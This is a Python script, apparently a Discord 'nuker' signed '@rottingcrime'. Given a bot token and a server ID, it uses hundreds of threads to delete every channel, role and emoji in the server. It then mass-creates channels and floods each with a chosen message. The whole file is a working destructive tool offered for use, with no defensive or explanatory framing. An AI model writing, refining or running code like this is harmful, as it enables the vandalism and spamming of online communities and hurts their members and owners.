import threading
import json
import requests
import os
import logging
from colorama import Fore, init

init(autoreset=True)

logging.getLogger('discord').setLevel(logging.ERROR)
logging.getLogger('discord.http').setLevel(logging.ERROR)
logging.getLogger('discord.state').setLevel(logging.ERROR)

def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

def set_title(title):
    if os.name == 'nt':
        os.system(f"title {title}")

def get_token():
    while True:
        t = input(f"{Fore.RED}BOT TOKEN: ")
        r = requests.get('https://discord.com/api/v9/users/@me', headers={'Authorization': f"Bot {t}"})
        if r.status_code == 200:
            print(f"{Fore.RED}[+] Token valid.")
            return t
        print(f"{Fore.RED}[!] Invalid token.")

def get_guild(token):
    while True:
        g = input(f"{Fore.RED}GUILD ID: ")
        if len(g) > 10:
            r = requests.get(f"https://discord.com/api/v9/guilds/{g}", headers={'Authorization': f"Bot {token}"})
            if r.status_code == 200:
                print(f"{Fore.RED}[+] Guild valid.")
                return g
        print(f"{Fore.RED}[!] Invalid guild ID.")

def get_int(prompt):
    while True:
        try:
            return int(input(f"{Fore.RED}{prompt}"))
        except ValueError:
            print(f"{Fore.RED}[!] Enter a valid number.")

def del_channel(cid, token):
    h = {'Authorization': f"Bot {token}"}
    for _ in range(3):
        try:
            r = requests.delete(f"https://discord.com/api/v9/channels/{cid}", headers=h, timeout=5)
            if r.status_code == 200:
                return
        except:
            pass

def del_channels(token, guild):
    h = {'Authorization': f"Bot {token}"}
    try:
        r = requests.get(f"https://discord.com/api/v9/guilds/{guild}/channels", headers=h, timeout=10)
        channels = r.json()
    except:
        return
    print(f"{Fore.RED}[+] Deleting {len(channels)} channels...")
    threads = []
    for ch in channels:
        t = threading.Thread(target=del_channel, args=(ch['id'], token))
        t.start()
        threads.append(t)
        if len(threads) >= 200:
            for x in threads:
                x.join()
            threads = []
    for x in threads:
        x.join()

def del_role(rid, guild, token):
    try:
        requests.delete(f"https://discord.com/api/v9/guilds/{guild}/roles/{rid}", headers={'Authorization': f"Bot {token}"}, timeout=5)
    except:
        pass

def del_roles(token, guild):
    h = {'Authorization': f"Bot {token}"}
    try:
        r = requests.get(f"https://discord.com/api/v9/guilds/{guild}/roles", headers=h, timeout=10)
        roles = r.json()
    except:
        return
    deletable = [x for x in roles if x['name'] != '@everyone']
    print(f"{Fore.RED}[+] Deleting {len(deletable)} roles...")
    threads = []
    for role in deletable:
        t = threading.Thread(target=del_role, args=(role['id'], guild, token))
        t.start()
        threads.append(t)
        if len(threads) >= 200:
            for x in threads:
                x.join()
            threads = []
    for x in threads:
        x.join()

def del_emoji(eid, guild, token):
    try:
        requests.delete(f"https://discord.com/api/v9/guilds/{guild}/emojis/{eid}", headers={'Authorization': f"Bot {token}"}, timeout=5)
    except:
        pass

def del_emojis(token, guild):
    h = {'Authorization': f"Bot {token}"}
    try:
        r = requests.get(f"https://discord.com/api/v9/guilds/{guild}/emojis", headers=h, timeout=10)
        emojis = r.json()
    except:
        return
    print(f"{Fore.RED}[+] Deleting {len(emojis)} emojis...")
    threads = []
    for e in emojis:
        t = threading.Thread(target=del_emoji, args=(e['id'], guild, token))
        t.start()
        threads.append(t)
        if len(threads) >= 200:
            for x in threads:
                x.join()
            threads = []
    for x in threads:
        x.join()

def spam_channel(guild, token, name, msg, count, stats, lock):
    h = {'Authorization': f"Bot {token}", 'Content-Type': 'application/json'}
    try:
        r = requests.post(f"https://discord.com/api/v9/guilds/{guild}/channels", headers=h, json={'name': name, 'type': 0}, timeout=10)
        if r.status_code == 201:
            cid = r.json()['id']
            for _ in range(count):
                try:
                    rr = requests.post(f"https://discord.com/api/v9/channels/{cid}/messages", headers=h, json={'content': msg}, timeout=8)
                    with lock:
                        if rr.status_code == 200:
                            stats[0] += 1
                        else:
                            stats[1] += 1
                except:
                    with lock:
                        stats[1] += 1
        else:
            with lock:
                stats[1] += count
    except:
        with lock:
            stats[1] += count

def nuke(token, guild):
    print(f"{Fore.RED}[+] Starting nuke...")
    
    t1 = threading.Thread(target=del_emojis, args=(token, guild))
    t2 = threading.Thread(target=del_roles, args=(token, guild))
    t3 = threading.Thread(target=del_channels, args=(token, guild))
    t1.start()
    t2.start()
    t3.start()
    t1.join()
    t2.join()
    t3.join()
    
    msg = input(f"{Fore.RED}MESSAGE: ")
    total = get_int("msg count: ")
    
    per = 5
    needed = max(1, total // per)
    print(f"{Fore.RED}[+] Deploying {needed} channels for {total} messages...")
    
    stats = [0, 0]
    lock = threading.Lock()
    threads = []
    name = "\U0001F987"
    
    for _ in range(needed):
        t = threading.Thread(target=spam_channel, args=(guild, token, name, msg, per, stats, lock))
        t.start()
        threads.append(t)
        if len(threads) >= 200:
            for x in threads:
                x.join()
            threads = []
    
    for x in threads:
        x.join()
    
    remaining = total % 5
    if remaining > 0:
        spam_channel(guild, token, name, msg, remaining, stats, lock)
    
    print(f"{Fore.RED}[+] Done. Sent {stats[0]}/{total} ({stats[1]} failed).")
    input(f"{Fore.RED}[+] Press Enter to exit...")

banner = f"""{Fore.RED}
⠙⢷⣶⣄⡀⠀⠀⠀⠀⠀⢀⣀⣀⣀⡀⠀⢀⡀⣰⣿⡿
⠀⣸⣿⣿⣿⣦⠀⠀⠀⠀⠀⠉⠿⠿⣿⣶⣿⣿⡿⠛⠁
⠀⠈⠻⣿⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠈⠈⠉⠻⠁⠀⠀
⠀⠀⢀⣿⣿⣿⣿⠀⢀⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⠈⠻⣿⣿⣷⣾⣷⡾⠀⣀⣤⣶⣶⣶⣶⣤⣄⠀
⠀⠀⠀⠀⠀⠘⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡿⠛⠋⠑
⠀⠀⠀⠀⠀⠀⢹⠟⠛⠉⠉⠙⠻⡟⠁⠀⠈⠁⠀⠀⠀
{Fore.RESET}"""

clear()
set_title("@rottingcrime")
print(banner)
print()

tkn = get_token()
svr = get_guild(tkn)
nuke(tkn, svr)
